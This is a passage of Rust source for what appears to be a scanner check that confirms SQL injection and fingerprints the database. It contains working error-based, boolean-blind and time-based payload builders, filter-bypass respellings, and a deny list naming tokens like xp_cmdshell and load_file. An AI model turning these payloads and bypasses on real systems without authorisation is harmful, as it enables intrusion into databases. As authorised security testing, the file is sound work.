//! SQL injection fingerprint (WP-83). Exploitation stops at proof.
//!
//! Owner's decision: once an injection is found, this check confirms it and fingerprints the database, and does
//! nothing else. It reads exactly three values, the version of the DBMS, the current database name and the current
//! user, from a fixed list of expressions ([`Dbms::version`], [`Dbms::database`], [`Dbms::user`]). It never reads a
//! table, a row, a credential or a file, never sends a stacked statement (no `;`), a `UNION`, a comment or a write,
//! and never runs a command. [`safe`] checks every payload against that before it is sent; one that fails is not
//! sent and ends the check for the insertion point.
//!
//! Before the techniques runs stage 0, which needs no errors and no waiting and sends only comparisons of pages
//! (normalised: long tokens that contain a digit, such as nonces, timestamps and CSRF tokens, are blanked, and
//! whitespace is folded), each compared twice:
//! - a lone quote against a balanced pair (a different page for the lone quote means the value sits in a string);
//! - for a numeric value, `v`, `v-0` and `v+7-7` give one page and a control `v+7` gives another (the value is
//!   evaluated as a number);
//! - for a string value, the value split in two and joined with `||` (PostgreSQL, Oracle, SQLite), `+` (SQL Server) or
//!   an adjacent literal (MySQL): exactly one operator that returns the normal page names the family.
//!
//! Stage 0 never reports on its own: it only orders what follows (string or number context first, the likely DBMS
//! first), so a finding always comes through a technique below and the three reads happen as before. The same
//! ordering uses the hints the scan already has (the `Server` and `X-Powered-By` headers, cookie names and database
//! error text on the page; the WP-82 technology fingerprint lives in a crate this one does not depend on, so it is
//! not used). When stage 0 or an error message names the DBMS, the sleep probes of the others are not sent.
//!
//! Each insertion point has a request budget ([`POINT_BUDGET`], [`crate::Options::fingerprint_budget`]). Every
//! request counts. When it is spent before the injection is proven, the check stops and records an inconclusive
//! outcome (an `info` finding that says nothing about the parameter). The budget covers finding and proving the
//! injection; once that is done, the reads of the three values are limited by [`MAX_VERSION`] and [`MAX_NAME`] (a
//! boolean-blind read takes several requests per character) and are counted but not cut off.
//!
//! Three techniques, tried in order (the first that proves the injection wins):
//! - error based: the three values come back inside a database error message (MySQL, PostgreSQL, SQL Server);
//! - boolean blind: an always-true and an always-false condition give two different pages (twice), a condition that
//!   only one DBMS can evaluate names it, and each value is read one character at a time by comparisons (at most
//!   [`MAX_VERSION`] and [`MAX_NAME`] characters), through the same two pages (MySQL, PostgreSQL, SQL Server, SQLite);
//! - time based: a delay only one DBMS has delays the answer and a delay of zero does not (MySQL, PostgreSQL, SQL
//!   Server); this names the DBMS and nothing else. SQL Server has no delay inside an expression: its `WAITFOR DELAY
//!   '0:0:N'` is a statement of its own, which T-SQL accepts after the original one without a `;`. That one fixed
//!   form is the only statement [`safe`] lets through besides the original query: a delay of at most [`DELAY_SECS`]
//!   seconds, nothing after it, never combined with anything else, and it reads nothing.
//!
//! The check is intrusive, so it is off unless named ([`crate::OPT_IN`]) and refuses a target the user has not
//! confirmed ([`crate::Options::fingerprint_confirmed`]). Every request goes through [`Shared::send`], so the scope
//! gate, its rate limit, the scan's request cap and delay apply, and the check adds a pause of its own (`PACE`)
//! before each probe.

use std::sync::Arc;
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, AtomicI64, AtomicUsize, Ordering};
use std::time::Duration;

use crate::checks::{self, DELAY, DELAY_SECS, Hit};
use crate::{Answer, Confidence, Point, Req, Severity, Shared};

pub const SQLI_FINGERPRINT: &str = "active-sqli-fingerprint";

/// The most requests the check sends to one insertion point before it proves the injection (the default of
/// [`crate::Options::fingerprint_budget`]).
pub const POINT_BUDGET: usize = 40;

/// The pause before each probe, on top of the scan's delay and the gate's rate limit.
const PACE: Duration = Duration::from_millis(15);
/// The most characters read of a version string and of a name.
const MAX_VERSION: usize = 24;
const MAX_NAME: usize = 32;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Dbms {
    MySql,
    Postgres,
    Mssql,
    Sqlite,
    Oracle,
}

const ALL: [Dbms; 5] = [
    Dbms::MySql,
    Dbms::Postgres,
    Dbms::Mssql,
    Dbms::Sqlite,
    Dbms::Oracle,
];

impl Dbms {
    /// The name a caller gives as a hint (see [`crate::Options::dbms_hints`]).
    fn hinted(name: &str) -> Option<Self> {
        match name.trim().to_ascii_lowercase().as_str() {
            "mysql" | "mariadb" => Some(Self::MySql),
            "postgres" | "postgresql" => Some(Self::Postgres),
            "mssql" | "sqlserver" => Some(Self::Mssql),
            "sqlite" => Some(Self::Sqlite),
            "oracle" => Some(Self::Oracle),
            _ => None,
        }
    }

    fn name(self) -> &'static str {
        match self {
            Self::MySql => "MySQL or MariaDB",
            Self::Postgres => "PostgreSQL",
            Self::Mssql => "Microsoft SQL Server",
            Self::Sqlite => "SQLite",
            Self::Oracle => "Oracle Database",
        }
    }

    // The only expressions this check ever asks a database to evaluate (besides constants and sleeps).
    fn version(self) -> &'static str {
        match self {
            Self::MySql | Self::Postgres => "VERSION()",
            Self::Mssql => "@@VERSION",
            Self::Sqlite => "SQLITE_VERSION()",
            // Oracle has no version function: this one read of the banner is the single `FROM` besides the
            // PostgreSQL sleep that [`safe`] allows.
            Self::Oracle => ORACLE_BANNER,
        }
    }

    fn database(self) -> Option<&'static str> {
        match self {
            Self::MySql => Some("DATABASE()"),
            Self::Postgres => Some("CURRENT_DATABASE()"),
            Self::Mssql => Some("DB_NAME()"),
            Self::Oracle => Some("SYS_CONTEXT('USERENV','DB_NAME')"),
            Self::Sqlite => None,
        }
    }

    fn user(self) -> Option<&'static str> {
        match self {
            Self::MySql => Some("CURRENT_USER()"),
            Self::Postgres => Some("CURRENT_USER"),
            Self::Mssql => Some("SYSTEM_USER"),
            Self::Oracle => Some("USER"),
            Self::Sqlite => None,
        }
    }

    /// A condition that is true on this DBMS and an error (so, not true) on the others.
    fn probe(self) -> &'static str {
        match self {
            Self::MySql => "CONNECTION_ID()>0",
            Self::Postgres => "PG_BACKEND_PID()>0",
            Self::Mssql => "@@SPID>0",
            Self::Sqlite => "LENGTH(SQLITE_VERSION())>0",
            Self::Oracle => "ROWNUM>0",
        }
    }

    /// A condition whose evaluation fails with an error message that quotes `expr` (prefixed with `marker` where
    /// the DBMS allows a text prefix). SQLite has no such error.
    fn error_cond(self, marker: &str, expr: &str) -> Option<String> {
        match self {
            Self::MySql => Some(format!("EXTRACTVALUE(1,CONCAT(0x7e,({expr})))")),
            Self::Postgres => Some(format!("1=CAST(('{marker}'||({expr})) AS INT)")),
            Self::Mssql => Some(format!("1=CONVERT(INT,('{marker}'+({expr})))")),
            Self::Sqlite | Self::Oracle => None,
        }
    }

    /// The numeric code of the character of `expr` at `pos` (1 based); null (so not greater than anything) past the end.
    fn char_code(self, expr: &str, pos: usize) -> String {
        match self {
            Self::MySql | Self::Mssql => format!("ASCII(SUBSTRING(({expr}),{pos},1))"),
            Self::Postgres | Self::Oracle => format!("ASCII(SUBSTR(({expr}),{pos},1))"),
            Self::Sqlite => format!("UNICODE(SUBSTR(({expr}),{pos},1))"),
        }
    }

    /// A condition that makes the server sleep `secs` seconds. SQL Server has none inside an expression (see
    /// [`Dbms::delay_payload`]).
    fn sleep_cond(self, secs: u64) -> Option<String> {
        match self {
            Self::MySql => Some(format!("SLEEP({secs})")),
            Self::Postgres => Some(format!("1=(SELECT 1 FROM PG_SLEEP({secs}))")),
            Self::Mssql | Self::Sqlite | Self::Oracle => None,
        }
    }

    /// The whole payload that makes the server wait `secs` seconds, or `None` when this DBMS has no way. SQL Server's
    /// `WAITFOR DELAY` follows the original statement (no `;`, no comment: the query's own closing quote ends the
    /// time literal in a quoted value).
    fn delay_payload(self, ctx: Ctx, orig: &str, secs: u64) -> Option<String> {
        if self == Self::Mssql {
            let stmt = ctx.tamper.apply(&format!(" WAITFOR DELAY '0:0:{secs}"));
            return Some(if ctx.quoted {
                format!("{orig}'{stmt}")
            } else {
                format!("{orig}{stmt}'")
            });
        }
        self.sleep_cond(secs).map(|c| ctx.wrap(orig, &c))
    }
}

/// The DBMS the caller hinted at for this target (from the technology fingerprint, WP-82), if any. It is one weak
/// hint among the others (headers, cookie names, stage 0): it moves that DBMS up the order and skips nothing, so a
/// wrong hint costs requests and never a result. An unknown name is ignored.
fn api_hint(sh: &Shared, req: &Req) -> Option<Dbms> {
    let key = format!("{}:{}", req.host.to_ascii_lowercase(), req.port);
    sh.opts
        .dbms_hints
        .iter()
        .find(|(t, _)| t.eq_ignore_ascii_case(&key))
        .and_then(|(_, h)| Dbms::hinted(h))
}

/// Oracle's version banner: the one system view this check reads, one row.
const ORACLE_BANNER: &str = "SELECT BANNER FROM V$VERSION WHERE ROWNUM=1";

/// How the probes are spelled to get past a filter that matches the plain form. A transform changes spelling only:
/// the statement means the same, so it stays inside what [`safe`] checks (which looks at the plain meaning:
/// case-folded, whitespace folded to spaces). Text inside quotes is never changed.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Tamper {
    /// As written.
    Plain,
    /// `AnD`, `sElEcT`: a filter that matches `AND` or `and` only.
    MixedCase,
    /// A tab for every space: a filter that looks for spaces.
    Tab,
    /// `ANANDD`: a filter that strips `AND` once.
    Doubled,
}

impl Tamper {
    const FILTER_BYPASSES: [Tamper; 3] = [Tamper::MixedCase, Tamper::Tab, Tamper::Doubled];

    fn name(self) -> &'static str {
        match self {
            Self::Plain => "plain",
            Self::MixedCase => "mixed-case keywords",
            Self::Tab => "tabs for spaces",
            Self::Doubled => "doubled AND",
        }
    }

    fn apply(self, s: &str) -> String {
        if self == Self::Plain {
            return s.to_string();
        }
        let mut out = String::with_capacity(s.len() + 8);
        let (mut quoted, mut word) = (false, String::new());
        let flush = |w: &mut String, out: &mut String| {
            // A word that starts with a digit (`0x7e`, `1e5`) is a number: left alone.
            let numeric = w.chars().next().is_some_and(|c| c.is_ascii_digit());
            match self {
                Self::MixedCase if !numeric => {
                    out.extend(w.chars().enumerate().map(|(i, c)| {
                        if i % 2 == 0 {
                            c.to_ascii_uppercase()
                        } else {
                            c.to_ascii_lowercase()
                        }
                    }));
                }
                Self::Doubled if w.eq_ignore_ascii_case("and") => out.push_str("ANANDD"),
                _ => out.push_str(w),
            }
            w.clear();
        };
        for c in s.chars() {
            if quoted {
                out.push(c);
                quoted = c != '\'';
            } else if c == '\'' {
                flush(&mut word, &mut out);
                out.push(c);
                quoted = true;
            } else if c.is_ascii_alphanumeric() || matches!(c, '_' | '$' | '@') {
                word.push(c);
            } else {
                flush(&mut word, &mut out);
                out.push(if c == ' ' && self == Self::Tab { '\t' } else { c });
            }
        }
        flush(&mut word, &mut out);
        out
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct Ctx {
    /// The value sits in quotes in the query (`WHERE id = '1' AND ...`), otherwise it is a number (`WHERE id = 1 AND ...`).
    quoted: bool,
    tamper: Tamper,
}

impl Ctx {
    const fn new(quoted: bool, tamper: Tamper) -> Self {
        Self { quoted, tamper }
    }

    /// `orig` with the condition `cond` added, so that the rest of the query stays valid. No comment, no `;`.
    fn wrap(self, orig: &str, cond: &str) -> String {
        let (and, cond) = (self.tamper.apply(" AND "), self.tamper.apply(cond));
        if self.quoted {
            format!("{orig}'{and}{cond}{and}'1'='1")
        } else {
            format!("{orig}{and}{cond}")
        }
    }
}

/// Why the check ended without a verdict.
#[derive(Debug, PartialEq, Eq)]
enum Stop {
    /// The scan was stopped, a limit was reached, the gate refused, or a payload failed [`safe`].
    Halt,
    /// The insertion point's request budget was spent before the injection was proven.
    Budget,
}

/// What the check knows about the DBMS and the context before and while it probes: only an order, never a verdict.
#[derive(Debug, Clone, Default)]
struct Hints {
    score: [i32; 5],
    /// Set when stage 0 or an error message names the family: only these are tried by the error and sleep probes.
    family: Vec<Dbms>,
    /// Whether the value sits in quotes, when stage 0 could tell.
    quoted: Option<bool>,
    /// What stage 0 saw, for the finding.
    notes: Vec<String>,
}

impl Hints {
    fn idx(d: Dbms) -> usize {
        ALL.iter().position(|x| *x == d).unwrap_or(0)
    }

    fn weigh(&mut self, d: Dbms, n: i32) {
        self.score[Self::idx(d)] += n;
    }

    /// The family is `ds` (or what is left of the earlier family after intersecting with it).
    fn firm(&mut self, ds: &[Dbms]) {
        for d in ds {
            self.weigh(*d, 10);
        }
        if self.family.is_empty() {
            self.family = ds.to_vec();
        } else {
            let both: Vec<Dbms> = self.family.iter().copied().filter(|d| ds.contains(d)).collect();
            if !both.is_empty() {
                self.family = both;
            }
        }
    }

    /// All candidates, the likeliest first (ties keep the fixed order).
    fn order(&self) -> Vec<Dbms> {
        let mut v = ALL.to_vec();
        v.sort_by_key(|d| -self.score[Self::idx(*d)]);
        v
    }

    /// The candidates the error and sleep probes try: the family when it is known, otherwise all, likeliest first.
    fn narrow(&self) -> Vec<Dbms> {
        if self.family.is_empty() {
            self.order()
        } else {
            self.family.clone()
        }
    }

    /// From the headers and cookie names of a page. Weak hints: they move a candidate up and nothing more.
    fn learn_headers(&mut self, headers: &[(String, String)]) {
        let has = |name: &str, needle: &str| {
            headers
                .iter()
                .any(|(k, v)| k == name && v.to_ascii_lowercase().contains(needle))
        };
        let server_or_power = |needle: &str| has("server", needle) || has("x-powered-by", needle);
        if server_or_power("asp.net")
            || has("server", "iis")
            || headers.iter().any(|(k, _)| k == "x-aspnet-version")
        {
            self.weigh(Dbms::Mssql, 2);
        }
        if server_or_power("php") {
            self.weigh(Dbms::MySql, 2);
        }
        if server_or_power("weblogic") || server_or_power("jboss") || server_or_power("servlet") {
            self.weigh(Dbms::Oracle, 1);
        }
        if server_or_power("django") || server_or_power("gunicorn") || server_or_power("werkzeug") {
            self.weigh(Dbms::Postgres, 1);
        }
        for (_, v) in headers.iter().filter(|(k, _)| k == "set-cookie") {
            let name = v.split('=').next().unwrap_or("").trim().to_ascii_lowercase();
            match name.as_str() {
                "phpsessid" | "laravel_session" => self.weigh(Dbms::MySql, 2),
                "asp.net_sessionid" | ".aspxauth" => self.weigh(Dbms::Mssql, 2),
                "jsessionid" => self.weigh(Dbms::Oracle, 1),
                "csrftoken" | "sessionid" => self.weigh(Dbms::Postgres, 1),
                _ => {}
            }
        }
    }

    /// From a page the lone quote produced, when the unchanged page does not say the same: one DBMS's own error text.
    fn learn_error(&mut self, quote: &Answer, base: &Answer) {
        let (q, b) = (quote.body.to_ascii_lowercase(), base.body.to_ascii_lowercase());
        let mut found: Vec<Dbms> = Vec::new();
        for (needle, d) in ERROR_TEXT {
            if q.contains(needle) && !b.contains(needle) && !found.contains(d) {
                found.push(*d);
            }
        }
        if let [d] = found[..] {
            self.firm(&[d]);
            self.notes
                .push(format!("the error text of the page named {}", d.name()));
        }
    }
}

/// Text a database error shows, and the DBMS it belongs to.
const ERROR_TEXT: &[(&str, Dbms)] = &[
    ("error in your sql syntax", Dbms::MySql),
    ("mysql", Dbms::MySql),
    ("mariadb", Dbms::MySql),
    ("postgres", Dbms::Postgres),
    ("unterminated quoted string", Dbms::Postgres),
    ("pg_query", Dbms::Postgres),
    ("unclosed quotation mark", Dbms::Mssql),
    ("microsoft sql", Dbms::Mssql),
    ("odbc sql server", Dbms::Mssql),
    ("ora-0", Dbms::Oracle),
    ("ora-1", Dbms::Oracle),
    ("oracle", Dbms::Oracle),
    ("sqlite", Dbms::Sqlite),
];

/// Whether a page reads as a database or application error.
fn looks_like_error(a: &Answer) -> bool {
    let b = a.body.to_ascii_lowercase();
    a.status >= 500
        || ERROR_TEXT.iter().any(|(n, _)| b.contains(n))
        || ["syntax error", "unclosed", "unterminated", "quoted string"]
            .iter()
            .any(|w| b.contains(w))
}

/// One insertion point's probing: the way to the target, the request count against the budget, the page of the
/// unchanged value and what has been learned.
struct Pt<'a> {
    sh: &'a Shared,
    req: &'a Req,
    point: &'a Point,
    budget: usize,
    sent: AtomicUsize,
    /// Whether the budget still applies (until the injection is proven).
    enforce: AtomicBool,
    last_flow: AtomicI64,
    base: Mutex<Option<Arc<Answer>>>,
    hints: Mutex<Hints>,
}

impl<'a> Pt<'a> {
    fn new(sh: &'a Shared, req: &'a Req, point: &'a Point, budget: usize) -> Self {
        Self {
            sh,
            req,
            point,
            budget,
            sent: AtomicUsize::new(0),
            enforce: AtomicBool::new(true),
            last_flow: AtomicI64::new(0),
            base: Mutex::new(None),
            hints: Mutex::new({
                let mut h = Hints::default();
                if let Some(d) = api_hint(sh, req) {
                    h.weigh(d, 3);
                }
                h
            }),
        }
    }

    fn hints(&self) -> Hints {
        self.hints
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .clone()
    }

    fn learn(&self, f: impl FnOnce(&mut Hints)) {
        f(&mut self
            .hints
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner));
    }

    /// The injection is proven: the budget no longer cuts the reads of the three values.
    fn proven(&self) {
        self.enforce.store(false, Ordering::SeqCst);
    }

    fn sent(&self) -> usize {
        self.sent.load(Ordering::SeqCst)
    }

    /// The page of the unchanged value, fetched once.
    async fn base(&self, orig: &str) -> Result<Arc<Answer>, Stop> {
        if let Some(b) = self
            .base
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .clone()
        {
            return Ok(b);
        }
        let b = Arc::new(go(self, orig).await?);
        self.learn(|h| h.learn_headers(&b.headers));
        *self
            .base
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner) = Some(b.clone());
        Ok(b)
    }
}

/// What was proven.
struct Fp {
    technique: &'static str,
    tamper: Tamper,
    dbms: Option<Dbms>,
    version: Option<String>,
    database: Option<String>,
    user: Option<String>,
    payload: String,
    flow_id: i64,
    certain: bool,
    /// What stage 0 saw (see [`Hints::notes`]).
    stage0: Vec<String>,
}

/// Whether a payload stays inside what this check promises: no stacked statement, comment, `UNION`, write, file or
/// command, no schema or system tables, and only the one `FROM` the PostgreSQL sleep or Oracle's version banner needs. Checked on every payload
/// before it is sent.
pub(crate) fn safe(payload: &str) -> bool {
    let low = fold(payload);
    const NEVER: &[&str] = &[
        ";",
        "--",
        "/*",
        "#",
        "union",
        "insert",
        "update",
        "delete",
        "drop",
        "alter",
        "create",
        "truncate",
        "exec",
        "xp_",
        "outfile",
        "dumpfile",
        "load_file",
        "load data",
        "information_schema",
        "pg_catalog",
        "pg_read",
        "sys.",
        "sysobjects",
        "mysql.",
        "sqlite_master",
        "password",
        "passwd",
        "shadow",
        "pg_shadow",
        "attach",
        "pragma",
        "xp_cmdshell",
        "openrowset",
        "lo_import",
        "utl_",
        "dbms_",
    ];
    if NEVER.iter().any(|w| low.contains(w)) || ["into", "copy"].iter().any(|w| has_word(&low, w)) {
        return false;
    }
    // The one statement allowed after the original query: `WAITFOR DELAY '0:0:N'` with N a second count up to
    // DELAY_SECS, once, and nothing after it.
    if let Some(i) = low.find("waitfor") {
        let Some(rest) = low[i + "waitfor".len()..].strip_prefix(" delay '0:0:") else {
            return false;
        };
        let n = rest.strip_suffix('\'').unwrap_or(rest);
        if low.matches("waitfor").count() != 1
            || n.is_empty()
            || n.len() > 2
            || !n.bytes().all(|b| b.is_ascii_digit())
            || n.parse::<u64>().is_ok_and(|n| n > DELAY_SECS)
        {
            return false;
        }
    }
    let froms = low
        .match_indices("from")
        .filter(|(i, _)| has_word_at(&low, *i, 4))
        .count();
    froms == 0
        || (froms == 1 && (low.contains("from pg_sleep(") || low.contains("from v$version where rownum=1)")))
}

/// The payload as a database reads its words: lowercase, and every run of whitespace (ASCII or Unicode, including
/// `\x0b`, `\x0c` and the non-breaking spaces) or control characters one space, so a check that needs a space cannot
/// be got round with another kind of blank.
fn fold(payload: &str) -> String {
    let blank = |c: char| c.is_whitespace() || c.is_control();
    let spaced: String = payload.chars().map(|c| if blank(c) { ' ' } else { c }).collect();
    spaced
        .to_lowercase()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

/// Whether the `len` bytes of `s` at `i` stand alone as a word (not inside a longer name).
fn has_word_at(s: &str, i: usize, len: usize) -> bool {
    let word = |c: char| c.is_alphanumeric() || matches!(c, '_' | '$' | '@' | '#');
    !s[..i].chars().next_back().is_some_and(word) && !s[i + len..].chars().next().is_some_and(word)
}

fn has_word(s: &str, w: &str) -> bool {
    s.match_indices(w).any(|(i, _)| has_word_at(s, i, w.len()))
}

/// A confirmed target is written `host:port`.
pub(crate) fn valid_target(t: &str) -> bool {
    t.rsplit_once(':').is_some_and(|(h, p)| {
        !h.is_empty()
            && h.chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | ':' | '[' | ']'))
            && p.parse::<u16>().is_ok()
    })
}

/// Probe, pace and read one answer. Never sends a payload that is not [`safe`], and never more than the budget allows
/// before the injection is proven.
async fn go(p: &Pt<'_>, payload: &str) -> Result<Answer, Stop> {
    if !safe(payload) {
        return Err(Stop::Halt);
    }
    if p.enforce.load(Ordering::SeqCst) && p.sent() >= p.budget {
        return Err(Stop::Budget);
    }
    p.sent.fetch_add(1, Ordering::SeqCst);
    tokio::time::sleep(PACE).await;
    let a =
        p.sh.send(p.req, p.req.bytes(Some((p.point, payload))))
            .await
            .ok_or(Stop::Halt)?;
    p.last_flow.store(a.flow_id, Ordering::SeqCst);
    Ok(a)
}

/// A page as it is compared: whitespace folded, and every token that has a digit and six characters or more (a nonce,
/// a timestamp, a CSRF token, a request id) blanked, so a page that differs only in those is the same page. Digits
/// joined by `-`, `:` or `.` are one token (`2026-12-02T10:11:12Z`).
fn scrub(body: &str) -> String {
    let cs: Vec<char> = body.chars().collect();
    let mut out = String::with_capacity(body.len());
    let mut i = 0;
    while i < cs.len() {
        let c = cs[i];
        if c.is_alphanumeric() || c == '_' {
            let start = i;
            while i < cs.len() {
                let joined = matches!(cs[i], '-' | ':' | '.')
                    && i > start
                    && cs[i - 1].is_ascii_digit()
                    && cs.get(i + 1).is_some_and(char::is_ascii_digit);
                if cs[i].is_alphanumeric() || cs[i] == '_' || joined {
                    i += 1;
                } else {
                    break;
                }
            }
            let tok = &cs[start..i];
            if tok.len() >= 6 && tok.iter().any(char::is_ascii_digit) {
                out.push('#');
            } else {
                out.extend(tok);
            }
        } else {
            if c.is_whitespace() {
                if !out.ends_with(' ') {
                    out.push(' ');
                }
            } else {
                out.push(c);
            }
            i += 1;
        }
    }
    out
}

fn same(a: &Answer, b: &Answer) -> bool {
    a.status == b.status && scrub(&a.body) == scrub(&b.body)
}

pub(crate) async fn run(sh: &Shared, req: &Req, point: &Point) {
    let key = format!("{}:{}", req.host.to_ascii_lowercase(), req.port);
    if !sh
        .opts
        .fingerprint_confirmed
        .iter()
        .any(|c| c.eq_ignore_ascii_case(&key))
    {
        sh.unconfirmed
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .insert(key);
        return;
    }
    let p = Pt::new(sh, req, point, sh.opts.fingerprint_budget);
    let fp = match prove(&p).await {
        Ok(Some(fp)) => fp,
        Err(Stop::Budget) => {
            checks::report(
                sh,
                req,
                point,
                p.last_flow.load(Ordering::SeqCst),
                Hit {
                    check: SQLI_FINGERPRINT,
                    title: "SQL injection fingerprint inconclusive (request budget reached)",
                    severity: Severity::Info,
                    confidence: Confidence::Tentative,
                    payload: String::new(),
                    detail: format!(
                        "In {} the check sent its budget of {} requests without proving an injection and stopped. \
                         This says nothing about whether the parameter is injectable: a page that answers every \
                         probe alike, or one that varies, uses the budget up. Nothing was read.",
                        req.label(point),
                        p.budget
                    ),
                    remediation: "Nothing to fix from this note. Test the parameter by hand, or raise the budget for \
                                  a target that needs more probes.",
                    cwe: 89,
                },
            );
            return;
        }
        _ => return,
    };
    let part = |label: &str, v: &Option<String>| v.as_ref().map(|v| format!(" {label}: {v}."));
    let mut found = format!(
        "In {} the injection was confirmed by a {} technique and the database identified as {}.",
        req.label(point),
        fp.technique,
        fp.dbms
            .map_or("unknown (no known DBMS answered its probe)", Dbms::name),
    );
    for p in [
        part("Version", &fp.version),
        part("Current database", &fp.database),
        part("Current user", &fp.user),
    ]
    .into_iter()
    .flatten()
    {
        found.push_str(&p);
    }
    if fp.tamper != Tamper::Plain {
        found.push_str(&format!(
            " A filter turned the plain probes away; the probes were respelled ({}), which changes their spelling only.",
            fp.tamper.name()
        ));
    }
    if !fp.stage0.is_empty() {
        found.push_str(&format!(
            " Before the technique, stage 0 compared pages only: {}. It chose the order of what followed and proved nothing by itself.",
            fp.stage0.join("; ")
        ));
    }
    found.push_str(
        " Exploitation stops here by design: no table, row, credential or file was read and no stacked or \
         destructive statement was sent.",
    );
    checks::report(
        sh,
        req,
        point,
        fp.flow_id,
        Hit {
            check: SQLI_FINGERPRINT,
            title: "SQL injection confirmed and fingerprinted (proof only)",
            severity: Severity::High,
            confidence: if fp.certain {
                Confidence::Certain
            } else {
                Confidence::Firm
            },
            payload: fp.payload,
            detail: found,
            remediation: "Use parameterised queries; never build SQL from request data. Run the application's \
                          database account with the least rights it needs, and keep database errors out of \
                          responses.",
            cwe: 89,
        },
    );
}

async fn prove(p: &Pt<'_>) -> Result<Option<Fp>, Stop> {
    let orig = match p.req.value(p.point) {
        v if v.is_empty() => "1".to_string(),
        v => v,
    };
    stage0(p, &orig).await?;
    if let Some(fp) = attempt(p, &orig, Tamper::Plain).await? {
        return Ok(Some(fp));
    }
    // Only when an always-true condition did not get the page of the unchanged value (a filter's refusal, or a filter
    // that cuts the keyword out) are the probes respelled; a page that shrugs the condition off is left alone. The
    // spelling that gets an always-true condition through is the one used, so the others cost one request each.
    if !rejected(p, &orig).await? {
        return Ok(None);
    }
    let base = p.base(&orig).await?;
    for t in Tamper::FILTER_BYPASSES {
        let a = go(p, &Ctx::new(false, t).wrap(&orig, "1=1")).await?;
        if a.status == base.status && same(&a, &base) {
            return attempt(p, &orig, t).await;
        }
    }
    Ok(None)
}

/// Whether a plain always-true condition got a different status or page from the unchanged value. A page that only
/// repeats the condition back is not a refusal.
async fn rejected(p: &Pt<'_>, orig: &str) -> Result<bool, Stop> {
    let base = p.base(orig).await?;
    let t = go(p, &Ctx::new(false, Tamper::Plain).wrap(orig, "1=1")).await?;
    Ok(t.status != base.status || (!same(&base, &t) && !t.body.contains("1=1")))
}

/// A lone quote, a balanced pair and two pairs after the value.
fn quote_probes(orig: &str) -> [String; 3] {
    [format!("{orig}'"), format!("{orig}''"), format!("{orig}''''")]
}

/// For a number: the value minus zero, the value plus 7 minus 7, and the control, the value plus 7.
fn arithmetic_probes(orig: &str) -> Option<[String; 3]> {
    (!orig.is_empty() && orig.len() <= 9 && orig.chars().all(|c| c.is_ascii_digit()))
        .then(|| [format!("{orig}-0"), format!("{orig}+7-7"), format!("{orig}+7")])
}

/// The value split in two, joined by each family's string concatenation: `||` (PostgreSQL, Oracle, SQLite), `+`
/// (SQL Server), and an adjacent literal (MySQL). Needs two characters and no quote in the value.
fn concat_probes(orig: &str) -> Option<[(&'static str, String, &'static [Dbms]); 3]> {
    let chars: Vec<char> = orig.chars().collect();
    if chars.len() < 2 || orig.contains('\'') {
        return None;
    }
    let (a, b): (String, String) = (
        chars[..chars.len() / 2].iter().collect(),
        chars[chars.len() / 2..].iter().collect(),
    );
    Some([
        (
            "`||`",
            format!("{a}'||'{b}"),
            &[Dbms::Postgres, Dbms::Oracle, Dbms::Sqlite],
        ),
        ("`+`", format!("{a}'+'{b}"), &[Dbms::Mssql]),
        ("an adjacent literal", format!("{a}' '{b}"), &[Dbms::MySql]),
    ])
}

/// Stage 0: comparisons of pages, each repeated, that need no error and no wait. They report nothing: they say which
/// context (a string or a number) and which DBMS family to try first.
async fn stage0(p: &Pt<'_>, orig: &str) -> Result<(), Stop> {
    let base = p.base(orig).await?;
    let mut notes: Vec<String> = Vec::new();

    // A lone quote against a balanced pair. A string breaks on the lone quote and takes the pair; a number breaks on
    // both. A page that echoes the value differs on the pair too, which the second pair (`''''`) shows.
    let [lone, pair, quad] = quote_probes(orig);
    let l = go(p, &lone).await?;
    p.learn(|h| h.learn_error(&l, &base));
    let q = go(p, &pair).await?;
    let mut quoted = false;
    if !same(&l, &q) && !looks_like_error(&q) {
        let q4 = go(p, &quad).await?;
        if same(&q, &q4) {
            let (l2, q2) = (go(p, &lone).await?, go(p, &pair).await?);
            quoted = same(&l, &l2) && same(&q, &q2);
        }
    }
    if quoted {
        notes.push(
            "a lone quote and a balanced pair gave different pages (the value sits in a string)".into(),
        );
    }

    // `v`, `v-0` and `v+7-7` are one number; `v+7` is another and must give another page.
    let mut numeric = false;
    if let Some([zero, plus, control]) = arithmetic_probes(orig) {
        let z = go(p, &zero).await?;
        if same(&z, &base) {
            let e = go(p, &plus).await?;
            if same(&e, &base) {
                let c = go(p, &control).await?;
                if !same(&c, &base) {
                    let (z2, e2, c2) = (go(p, &zero).await?, go(p, &plus).await?, go(p, &control).await?);
                    numeric = same(&z2, &base) && same(&e2, &base) && same(&c2, &c);
                }
            }
        }
    }
    if numeric {
        notes.push("`v-0` and `v+7-7` gave the page of `v` and the control `v+7` did not (the value is evaluated as a number)".into());
    }

    // The value split in two and joined by each DBMS family's concatenation: the one that returns the page names it.
    let mut family: Option<(&str, Vec<Dbms>)> = None;
    if let Some(forms) = concat_probes(orig).filter(|_| quoted) {
        let mut matching = Vec::new();
        for (name, payload, ds) in &forms {
            if same(&go(p, payload).await?, &base) {
                matching.push((*name, payload, *ds));
            }
        }
        if let [(name, payload, ds)] = matching[..] {
            // Again, for the one that matched and for the two that did not.
            let mut stable = same(&go(p, payload).await?, &base);
            for (n, other, _) in &forms {
                if *n != name {
                    stable &= !same(&go(p, other).await?, &base);
                }
            }
            if stable {
                family = Some((name, ds.to_vec()));
            }
        }
    }
    if let Some((name, ds)) = &family {
        let names: Vec<&str> = ds.iter().map(|d| d.name()).collect();
        notes.push(format!(
            "string concatenation with {name} returned the normal page and the other two did not ({})",
            names.join(" or ")
        ));
    }
    p.learn(|h| {
        h.quoted = if quoted {
            Some(true)
        } else if numeric {
            Some(false)
        } else {
            None
        };
        if let Some((_, ds)) = &family {
            h.firm(ds);
        }
        h.notes.extend(notes);
    });
    Ok(())
}

/// The techniques in order, spelled with `tamper`.
